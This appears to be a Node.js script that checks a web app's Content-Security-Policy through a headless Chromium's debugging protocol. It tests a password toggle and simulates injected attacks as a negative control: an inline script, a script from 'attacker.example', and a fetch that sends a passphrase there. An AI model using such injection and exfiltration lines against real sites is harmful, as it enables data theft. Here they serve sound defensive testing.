// Checks the Content-Security-Policy in a real browser (threat model, section 5, W10). Not part of `pnpm test`,
// because it needs a Chromium browser (Chrome or Edge).
//
//   1. pnpm build, then start the built app:  pnpm start   (uses your .env; a local one is enough)
//   2. Start the browser with a debugging port and a throwaway profile, for example on Windows:
//        "C:\Program Files (x86)\Microsoft\Edge\Application\msedge.exe" --headless=new --remote-debugging-port=9333 --user-data-dir=%TEMP%\prms-csp about:blank
//   3. node scripts/csp-browser-check.mjs http://localhost:3000/
//
// It loads the page, records every policy violation and console error, checks that React took over the page (the
// password show/hide button works), and then tries what injected code would try: run an inline script, load a script
// from another site and send data to another site. Expected: no violations on the page itself, the toggle works,
// and all three attacks are refused and reported as violations.
const url = process.argv[2] ?? "http://localhost:3000/";
const port = process.env.DEBUG_PORT ?? "9333";
let targets;
for (let i = 0; i < 40; i++) {
  try {
    targets = await (await fetch(`http://127.0.0.1:${port}/json/list`)).json();
    if (targets.some((t) => t.type === "page")) break;
  } catch {}
  await new Promise((r) => setTimeout(r, 500));
}
const page = targets.find((t) => t.type === "page");
const ws = new WebSocket(page.webSocketDebuggerUrl);
await new Promise((r) => ws.addEventListener("open", r, { once: true }));
let id = 0;
const pending = new Map();
const events = [];
ws.addEventListener("message", (m) => {
  const msg = JSON.parse(m.data);
  if (msg.id && pending.has(msg.id)) pending.get(msg.id)(msg);
  else if (msg.method) events.push(msg);
});
const send = (method, params = {}) =>
  new Promise((resolve) => {
    const n = ++id;
    pending.set(n, resolve);
    ws.send(JSON.stringify({ id: n, method, params }));
  });
const evaluate = async (expression) => (await send("Runtime.evaluate", { expression, awaitPromise: true, returnByValue: true })).result?.result?.value;

await send("Runtime.enable");
await send("Log.enable");
await send("Page.enable");
await send("Page.addScriptToEvaluateOnNewDocument", {
  source: `window.__csp = []; document.addEventListener("securitypolicyviolation", (e) => window.__csp.push(e.violatedDirective + " " + (e.blockedURI || "inline")));`,
});
await send("Page.navigate", { url });
await new Promise((r) => setTimeout(r, 6000));

const violations = await evaluate("JSON.stringify(window.__csp)");
const before = await evaluate(`document.querySelectorAll('.pw input[type=password]').length`);
const clicked = await evaluate(`(() => { const b = document.querySelector('.pw .pw-toggle'); if (!b) return 'no toggle button'; b.click(); return 'clicked'; })()`);
await new Promise((r) => setTimeout(r, 500));
const after = await evaluate(`document.querySelectorAll('.pw input[type=password]').length`);
const consoleErrors = events
  .filter((e) => (e.method === "Runtime.consoleAPICalled" && e.params.type === "error") || (e.method === "Log.entryAdded" && e.params.entry.level === "error") || e.method === "Runtime.exceptionThrown")
  .map((e) => e.params.entry?.text ?? e.params.args?.map((a) => a.value ?? a.description).join(" ") ?? e.params.exceptionDetails?.exception?.description ?? e.params.exceptionDetails?.text);
// Negative control: what an attacker's injected markup would try.
await evaluate(`(() => { window.__ran = false; const s = document.createElement('script'); s.textContent = 'window.__ran = true'; document.body.appendChild(s);
  const x = document.createElement('script'); x.src = 'https://attacker.example/steal.js'; document.body.appendChild(x); })()`);
const exfil = await evaluate(`fetch('https://attacker.example/collect', { method: 'POST', body: 'passphrase' }).then(() => 'sent', (e) => 'blocked: ' + e.message)`);
await new Promise((r) => setTimeout(r, 800));
const injectedRan = await evaluate("window.__ran");
const afterAttack = await evaluate("JSON.stringify(window.__csp)");
console.log(JSON.stringify({ injectedInlineScriptRan: injectedRan, exfiltration: exfil, violationsDuringAttack: JSON.parse(afterAttack || "[]") }, null, 2));
console.log(JSON.stringify({ url, violations: JSON.parse(violations || "[]"), passwordInputBefore: before, toggle: clicked, afterToggle: after, consoleErrors }, null, 2));
ws.close();
process.exit(0);
